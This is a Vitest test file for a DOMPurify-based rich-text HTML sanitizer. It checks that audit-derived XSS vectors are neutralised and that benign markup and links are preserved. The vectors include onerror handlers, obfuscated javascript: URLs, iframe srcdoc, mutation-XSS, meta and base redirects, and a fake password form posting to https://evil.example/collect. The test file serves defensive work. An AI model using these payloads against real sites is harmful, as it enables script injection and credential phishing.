// @vitest-environment jsdom
/**
 * Runs under jsdom on purpose: DOMPurify does not support happy-dom (see the DOMPurify
 * README). Under happy-dom 20 it returns unsanitized markup for several of the vectors
 * below, so a happy-dom run would test happy-dom, not the sanitizer configuration.
 */
import { describe, it, expect, vi, afterEach } from 'vitest';
import { htmlToPlainText, sanitizeRichTextHtml } from '@/utils/html-sanitizer';

/**
 * Vectors from the 1.4.0 security audit (FieldDisplay blocklist sanitizer), plus the
 * phishing and overlay cases that were verified live in the "Add Existing" selector.
 */
const ATTACK_VECTORS: Record<string, string> = {
  imgOnerror: '<img src=x onerror=alert(1)>',
  aMixedCaseJs: '<a href="JavaScript:alert(1)">click</a>',
  aLeadingSpaceJs: '<a href=" javascript:alert(1)">click</a>',
  aTabJs: '<a href="java&#x09;script:alert(1)">click</a>',
  aEntityJs: '<a href="&#106;avascript:alert(1)">click</a>',
  aVbscript: '<a href="vbscript:msgbox(1)">click</a>',
  aDataUpper: '<a href="DATA:text/html,<script>alert(1)</script>">click</a>',
  iframeSrcdocInline: '<iframe srcdoc="<script>parent.alert(document.domain)</script>"></iframe>',
  iframeSrcdocSameOriginScript:
    '<iframe srcdoc="<script src=/assets/00000000-0000-0000-0000-000000000000></script>"></iframe>',
  iframeSrcJs: '<iframe src="javascript:parent.alert(1)"></iframe>',
  iframeAsset: '<iframe src="/assets/00000000-0000-0000-0000-000000000000"></iframe>',
  objectData: '<object data="data:text/html,<script>alert(1)</script>"></object>',
  embedSrc: '<embed src="javascript:alert(1)">',
  svgXlink: '<svg><a xlink:href="javascript:alert(1)"><text x="10" y="20">click</text></a></svg>',
  svgAnimate:
    '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text x="10" y="20">click</text></a></svg>',
  formAction: '<form><button formaction="javascript:alert(1)">Save</button></form>',
  formExternal:
    '<form action="https://evil.example/collect"><input name=password type=password placeholder="Re-enter password"><button>OK</button></form>',
  baseTag: '<base href="https://evil.example/">',
  metaRefresh: '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  styleAttrOverlay: '<div style="position:fixed;inset:0;z-index:2147483647;background:#fff">Session expired</div>',
  classOverlay: '<div class="v-overlay active">Session expired</div>',
  styleElement: '<style>body{display:none}</style>text',
  mathMlStyleMxss: '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
  templateNested: '<template><img src=x onerror=alert(1)></template>',
  noscriptMxss: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  imgDataUri: '<img src="data:image/svg+xml,<svg onload=alert(1)>">',
  imgSrcset: '<img src="/assets/a.png" srcset="https://evil.example/a.png 1x, javascript:alert(1) 2x">',
  domClobbering: '<a id="location" name="cookie" href="https://example.com">x</a>',
};

const FORBIDDEN_ELEMENTS =
  'script, style, link, meta, base, iframe, frame, frameset, object, embed, form, input, button, select, textarea, svg, math, template, noscript';
const FORBIDDEN_ATTRIBUTES = ['style', 'class', 'id', 'name', 'srcdoc', 'srcset', 'formaction', 'action', 'xlink:href'];
const ALLOWED_URL_PROTOCOLS = ['http:', 'https:', 'mailto:'];

/** Parse sanitizer output into an inert document for inspection. */
function inspect(html: string): Document {
  return new DOMParser().parseFromString(html, 'text/html');
}

function expectNoActiveContent(html: string): void {
  const doc = inspect(html);

  expect(doc.querySelectorAll(FORBIDDEN_ELEMENTS)).toHaveLength(0);

  for (const element of Array.from(doc.body.querySelectorAll('*'))) {
    for (const { name, value } of Array.from(element.attributes)) {
      expect(name.startsWith('on'), `${element.tagName} keeps ${name}`).toBe(false);
      expect(FORBIDDEN_ATTRIBUTES, `${element.tagName} keeps ${name}`).not.toContain(name);

      if (name === 'href' || name === 'src') {
        expect(ALLOWED_URL_PROTOCOLS).toContain(new URL(value, window.location.href).protocol);
      }
    }
  }
}

describe('sanitizeRichTextHtml', () => {
  it.each(Object.entries(ATTACK_VECTORS))('neutralizes %s', (_name, payload) => {
    expectNoActiveContent(sanitizeRichTextHtml(payload));
  });

  it.each([
    ['<img src=x onerror=alert(1)>', '<img src="x">'],
    ['<a href="JavaScript:alert(1)">click</a>', '<a>click</a>'],
    ['<img src="data:image/svg+xml,<svg onload=alert(1)>">', '<img>'],
    [ATTACK_VECTORS.formExternal, 'OK'],
    [ATTACK_VECTORS.styleAttrOverlay, '<div>Session expired</div>'],
    [ATTACK_VECTORS.classOverlay, '<div>Session expired</div>'],
  ])('sanitizes %j to %j', (payload, expected) => {
    expect(sanitizeRichTextHtml(payload)).toBe(expected);
  });

  it('keeps benign rich text unchanged', () => {
    const richText =
      '<h2>Title</h2><p>Hello <strong>bold</strong> <em>italic</em> <u>under</u> <s>strike</s> <sub>2</sub><sup>3</sup></p>' +
      '<ul><li>One</li></ul><ol start="3"><li>Three</li></ol><blockquote>Quote</blockquote>' +
      '<pre><code>const a = 1;</code></pre><p>line<br>break</p><hr>' +
      '<img src="/assets/00000000-0000-0000-0000-000000000000?width=200" alt="Logo" width="200" height="100">' +
      '<table><thead><tr><th scope="col">Head</th></tr></thead><tbody><tr><td colspan="2">Cell</td></tr></tbody></table>';

    expect(sanitizeRichTextHtml(richText)).toBe(richText);
  });

  it('keeps http(s), relative and mailto links and forces a new tab without opener', () => {
    const links =
      '<a href="https://example.com/page" target="_self" rel="opener">ext</a>' +
      '<a href="/admin/content/pages/1">int</a>' +
      '<a href="mailto:team@example.com">mail</a>';

    expect(sanitizeRichTextHtml(links)).toBe(
      '<a href="https://example.com/page" target="_blank" rel="noopener noreferrer">ext</a>' +
        '<a href="/admin/content/pages/1" target="_blank" rel="noopener noreferrer">int</a>' +
        '<a href="mailto:team@example.com" target="_blank" rel="noopener noreferrer">mail</a>',
    );
  });

  it('strips style and class but keeps the text', () => {
    expect(sanitizeRichTextHtml('<span style="color:red" class="x">red</span>')).toBe('<span>red</span>');
  });

  it('falls back to escaped text when DOMPurify cannot run in the browser', async () => {
    vi.resetModules();
    vi.doMock('dompurify', () => ({
      default: () => ({ isSupported: false, addHook: vi.fn(), sanitize: vi.fn() }),
    }));

    const { sanitizeRichTextHtml: sanitizeWithoutSupport } = await import('@/utils/html-sanitizer');

    expect(sanitizeWithoutSupport('<img src=x onerror="alert(1)">')).toBe(
      '&lt;img src=x onerror=&quot;alert(1)&quot;&gt;',
    );
    vi.doUnmock('dompurify');
  });
});

describe('htmlToPlainText', () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('returns the visible text', () => {
    expect(htmlToPlainText('<p>Hello <strong>world</strong></p>')).toBe('Hello world');
    expect(htmlToPlainText('a < b and c > d')).toBe('a < b and c > d');
  });

  it('ignores script, style and template content', () => {
    expect(htmlToPlainText('<style>.x{color:red}</style><script>alert(1)</script><template>t</template>Text')).toBe('Text');
  });

  it('never parses the markup through an element of the live document', () => {
    const innerHtmlSetter = vi.spyOn(Element.prototype, 'innerHTML', 'set');

    htmlToPlainText('<img src="x" onerror="alert(1)">Text');

    const liveDocumentParses = innerHtmlSetter.mock.contexts.filter(
      (element) => (element as Element).ownerDocument === document,
    );
    expect(liveDocumentParses).toHaveLength(0);
  });
});
